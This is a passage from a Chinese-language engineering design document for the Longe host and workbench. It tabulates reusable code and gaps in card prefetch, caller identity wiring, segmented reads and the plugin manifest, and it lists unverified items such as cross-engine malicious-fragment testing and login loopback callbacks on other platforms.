交材料卡片预取」；发送前按指针调用分段读取并比对卡片原文与实取原文（不符则停发返回对照）；`Submission` 携带待发卡片编号/摘要进 `SubmissionFingerprintPayload`；`Note` 仅持久化 `(Uri, Digest, Classification)` 指针元数据（无痕会话不落盘），回放逐条重取核对摘要；`Revoke` 同步作废卡片与回执 |
| 接线调用方身份与分段桥接 | `host/Longe.Core/WiringCenter.cs`、`host/Longe.Host/HostResourceBridge.cs`、`web/wiring.js`、`web/shell.js` | `WiringRequest`、`ApplicationCenter.CallWiringAsync` / `Fly` / `CallResourceWiringAsync`、`HostResourceBridge.ReadItemAsync`、`web/shell.js` 的 `openProvider` | **可复用**：`CallResourceWiringAsync` 的代次/接线/在途撤权守卫，`window.Longe.openProvider(key)` 已有按用户点击打开提供方面板入口。<br>**缺口 1**：`WiringRequest` 与 `WiringRoutes` 投递给提供方时不含 Host 填报的调用方身份与发布者（#333 或 #335 须补）。<br>**缺口 2**：`HostResourceBridge.ReadItemAsync` 与 `CallResourceWiringAsync` 尚不支持分段参数 `(start, end)`（#336 补），且 `CallResourceWiringAsync` 遇页面未开直接返 `PROVIDER_STOPPED`，无「用户点打开并等待就绪（≤ 30 秒）再取」编排 | 在 Host 投递 `WiringRequest` 时附带不可伪造的调用方身份/发布者；在 #336 补齐分段读取后由 `HostResourceBridge` 透传；工作台点击「打开灯下并发送」时经 Host 受信路径打开提供方并等待就绪（≤ 30 秒，失败保留草稿与卡片） |
| 工作台清单与前端交互 | `apps/workbench/longe-plugin.json`、`apps/workbench/workbench.js`、`web/authority.js` | `workbench.js` 的 `send()`、`render()`、`present()`；`authority.js` 的 `resourceGrant()` | **可复用**：`send()` 的草稿版本校验、防重发与未选模型跳转流程。<br>**缺口**：清单未在 `provides` 声明 `ai.longe.workbench.ask@1`（操作 `offer`）；前端无输入区材料卡队列（最多 5 张、单张移除、不覆盖草稿、密级提醒、提供方失效置灰、原文不符对照确认、「打开灯下并发送」按钮） | 清单补 `provides: ai.longe.workbench.ask@1`（`offer`）；前端实现材料卡展示、作废态、原文对照与发送绑定，严禁应用调用直接触发 `send()` |

### 10.6 还没有核实的

- 灯下的开放接口、外部应用登录、读者书稿都还不存在，对侧文档同样是规划，需等灯下一侧实现后再做真实跨仓联调。
- 恶意片段实测仅在 macOS arm64 的 Chromium 引擎下完成；macOS 桌面壳内置 `WKWebView`（WebKit 引擎）对同类恶意载荷的细微差异未单独实测（白名单重建策略不依赖引擎默认拦截）。
- 登录回调与 D-118 增量同意二次回调已在调试版（.NET 10 Kestrel + Chromium）实测通过，macOS 外壳 `LongeShellCoreTests`（含 `NavigationGate`）已通过，但**打包后的 macOS 桌面壳 GUI 拉起系统浏览器并完成回环回调的真机交互未验证**。
- **Windows 与 Linux 实机**的临时回环监听、系统浏览器拉起与端口释放**未验证**（本机无对应环境）。
